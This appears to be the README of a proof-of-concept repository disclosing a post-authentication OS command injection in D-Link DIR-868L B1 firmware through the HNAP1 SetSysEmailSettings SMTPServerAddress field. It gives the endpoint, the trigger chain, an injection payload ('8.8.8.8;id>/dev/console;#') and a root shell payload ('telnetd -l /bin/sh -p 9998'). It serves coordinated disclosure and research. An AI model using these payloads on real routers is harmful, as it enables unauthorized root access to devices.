# D-Link DIR-868L B1 2.05WWB02 — SENDMAIL SMTPServerAddress OS Command Injection

## Summary

| Field | Value |
|---|---|
| Vendor | D-Link |
| Product | DIR-868L Wireless AC1750 Dual-Band Gigabit Router |
| Hardware revision | B1 |
| Tested firmware | 2.05WWB02 (buildver 2.05, buildno gbbf, buildrev b02, hwver B1, fw_sign wrgac02_dlink.2013gui_dir868lb) |
| CWE | CWE-78: Improper Neutralization of Special Elements used in an OS Command |
| Component | HNAP1 template `/etc/templates/hnap/SetSysEmailSettings.php` (entry point) and event handler `/etc/events/SENDMAIL.php` (sink) |
| Endpoint | `POST /HNAP1/` with SOAPAction `http://purenetworks.com/HNAP1/SetSysEmailSettings` |
| Auth required | Yes — valid HNAP1 administrator session (post-auth) |

## Relationship to other disclosures

**CVE-2026-149307** (published 2026-12-10, VulDB CNA) is a different vulnerability in the same product family: unauthenticated entry `/goform/form_emailsetting` writes `config.smtp_email_from_email_addr` into `/device/log/email/from`, and `MYDLINK_TESTMAIL` renders it unquoted in `/etc/scripts/mydlink/MYDLINKMAIL.php`. This repository covers a different file and trigger: the HNAP1 action `SetSysEmailSettings` writes `SMTPServerAddress` into `/device/log/email/smtp/server`, and the SENDMAIL event renders it unquoted in `/etc/events/SENDMAIL.php`. The two share the configuration tree and weakness class, not the vulnerable file or entry point.

**HNAP1 capture-replay (CWE-294)** is a separate vulnerability in the same firmware: replaying a captured authenticated request without credentials. That issue lowers the practical bar for reaching this post-auth sink, but it is an independent defect with its own disclosure and is not merged into this one. This submission requires a valid authenticated HNAP1 session and claims no pre-auth execution.

## Threat model and prerequisites

- The attacker has a valid HNAP1 administrator session: the two-step HMAC-MD5 login, the `uid` session cookie, and the per-request `HNAP_AUTH` header. This is a post-auth vulnerability.
- Exploitation without valid credentials is not claimed. Capture-replay can lower the entry bar, but that is the separate CWE-294 record above, not part of this one.
- Exploitation from outside the LAN was not demonstrated.
- The stored payload persists across reboots (the same Set action triggers a DBSAVE configuration save) and re-executes on every hourly schedule tick and every log-full event.

## Two defects and the trigger chain

1. **Unvalidated write.** `SetSysEmailSettings.php` copies every request field verbatim into the persistent XML configuration (`/device/log/email/*`) with no length, character, or format check. The response is `OK` for any payload.
2. **Unescaped interpolation at execution.** When the email feature runs, `/etc/events/SENDMAIL.php` reads those values and emits them via PHP `echo` string concatenation into a shell script; the service manager (SERVD) executes that output as root. `$mail_server` (the `SMTPServerAddress` field) is concatenated with no surrounding quotes.

Trigger chain: `SetSysEmailSettings` with `SysEmail=true`, `OnSchedule=true` → the Set action issues `service EMAIL restart` → `/etc/services/LOG.EMAIL.php` writes `/var/run/email_sch_loop.sh` (an `event SENDMAIL` line followed by an hourly timer) → `event SENDMAIL` invokes `phpsh /etc/events/SENDMAIL.php` → the concatenated command line runs as root. The `OnLogFull=true` path with a full log ring triggers the same handler.

## Environment and dependencies

- An owned or explicitly authorized DIR-868L B1 running firmware 2.05WWB02, or its isolated FirmAE full-system QEMU instance. All dynamic results in this repository were obtained on the FirmAE full-system QEMU emulation; no physical device was available.
- HNAP1 reachable over plaintext HTTP.
- Python 3 (verified on 3.10.12) and `requests` (verified 2.32.3):

  ```bash
  python3 -m pip install requests
  ```

## Repository layout

- `poc.py`: the only required entry point; login → baseline read → minimal benign payload → verification → try/finally restoration with read-back.
- `hnap_common.py`: minimal HNAP1 login, SOAP body, and `HNAP_AUTH` helpers used by `poc.py`.
- `experiments/`: optional hardened-verification scripts and their rules. Not required for review.
- `evidence/`: run logs and serial-console excerpts. See `evidence/README.md`.

The two top-level Python modules must remain in the same directory.

## Reproduction steps

1. Start the authorized device or isolated emulator instance and confirm HNAP1 answers on plaintext HTTP.

2. Configure the run:

   ```bash
   export HNAP_HOST="<device address>"
   read -rsp "HNAP administrator password: " HNAP_PWD; export HNAP_PWD; printf '\n'
   ```

3. Optional, for automatic execution-evidence extraction, point `SERIAL_LOG` at the emulator serial log:

   ```bash
   export SERIAL_LOG="<emulator serial console log path, e.g. qemu.final.serial.log of your instance>"
   ```

4. Run the PoC:

   ```bash
   python3 poc.py
   ```

5. The script logs in, reads the original email settings, and stores them for restoration.

6. It sends `SetSysEmailSettings` with `SysEmail=true`, `OnSchedule=true`, and `SMTPServerAddress` set to the minimal benign payload `8.8.8.8;id>/dev/console;#` and requires `SetSysEmailSettingsResult=OK`.

   XML escaping: the SOAP body is XML, so `>` inside the payload is transmitted as `&gt;`. The script performs this escaping automatically (`xml.sax.saxutils.escape`); the device stores the decoded value, and the `GetSysEmailSettings` read-back therefore shows `8.8.8.8;id&gt;/dev/console;#` — the escaped form of the same string. Do not hand-escape the value twice.

7. It waits for the trigger chain (service EMAIL restart → schedule loop → `event SENDMAIL`) and collects execution evidence: appended `SERVD`/`SENDMAIL`/`id:` lines from the serial log if `SERIAL_LOG` is set, otherwise a reminder that execution evidence needs the console.

8. It reads back `GetSysEmailSettings` and confirms the stored `SMTPServerAddress` contains the marker payload (defect 1: unvalidated persistent write).

9. The `finally` block always restores the original email configuration (`SysEmail=false`, `OnSchedule=false`, `SMTPServerAddress=""`) and verifies it by read-back. If restoration fails, it prints the original values and a manual-restoration warning. Do not discard that output.

All requests are separated by at least two seconds; login failure is not retried, avoiding the unrelated `login_antihacker` lockout.

## Expected result

A successful run prints, in order:

```text
[+] HNAP1 login ok (session secrets not displayed)
[*] baseline SMTPServerAddress: ''
[*] malicious Set: HTTP 200, Result=OK
[*] waiting for service EMAIL restart -> event SENDMAIL ...
    serial | SERVD: event [DBSAVE/default]
    serial | SERVD: stop service [EMAIL]
    serial | SERVD: start service [EMAIL]
    serial | SERVD: start service [LOG.EMAIL]
    serial | SERVD: event [SENDMAIL/default]
    serial | id: not found
[*] read-back SMTPServerAddress: '8.8.8.8;id&gt;/dev/console;#'
[*] cleanup Set (email feature off, server empty): HTTP 200, Result=OK
[+] cleanup verified, SMTPServerAddress now: ''
[VULNERABLE] unvalidated write persisted and the injected command executed (see serial lines above)
```

`id: not found` is the marker: the injected `id` executed (not found in the minimal PATH, which is itself proof of execution).

This exact output (including the serial evidence lines) was observed three consecutive times on 2026-12-17 against the FirmAE full-system QEMU emulation of firmware 2.05WWB02; all three runs exited with code 0 and are archived verbatim in `evidence/poc_run1.log` through `evidence/poc_run3.log`. The serial log can trail the trigger by a few hundred milliseconds, so the script polls the evidence window up to three times before reading back.

Verdicts and exit codes:

- `[VULNERABLE]` (exit 0): the payload persisted into the configuration. With `SERIAL_LOG` set, execution evidence (serial `SERVD`/`SENDMAIL`/`id:` lines) was also collected and printed. Without `SERIAL_LOG`, the line is prefixed `[CONFIRMED-WRITE]` and points to the manual console check — persistence alone is confirmed, execution must be checked on the serial console.
- `[NOT VULNERABLE]` (exit 1): a valid baseline existed and the Set was accepted, but the write did not persist for this tested version/state. A result for this tested version only, not a guarantee for other firmware.
- `[INCONCLUSIVE]` (exit 2): login failure, connectivity failure, missing baseline data, or interruption before a valid conclusion. Not evidence of a fix.

## Payload policy

The default demonstration is the minimal benign marker `8.8.8.8;id>/dev/console;#`: it runs `id`, routes its output to the serial console, and comments out the remainder of the email line. The public PoC starts no shell listener, installs no persistence, and leaves only the documented configuration change, which the script restores.

A stronger payload (`telnetd -l /bin/sh -p 9998`) was used in the original laboratory verification to prove root execution interactively. It is documented in `experiments/README.md` as an optional hardened experiment for isolated authorized environments only; it is not part of the default execution path and must be killed after verification.

## Evidence

See `evidence/README.md` for the required evidence set (multiple full run logs, serial-console excerpts, cleanup confirmations) and the redaction rules. Do not add asserted-but-unobserved screenshots or logs.

## End-of-Life Notice

D-Link has declared this product end-of-life and no longer supports it:

<https://supportannouncement.us.dlink.com/security/publication.aspx?name=SAP10397>

This repository is published to support vulnerability documentation, coordinated disclosure through VulDB, and assignment of a CVE record. It is for authorized security research only: the demonstration changes only the documented email settings, uses a benign marker command, and restores the configuration it modifies.

CVE ID and VulDB entry: Pending assignment
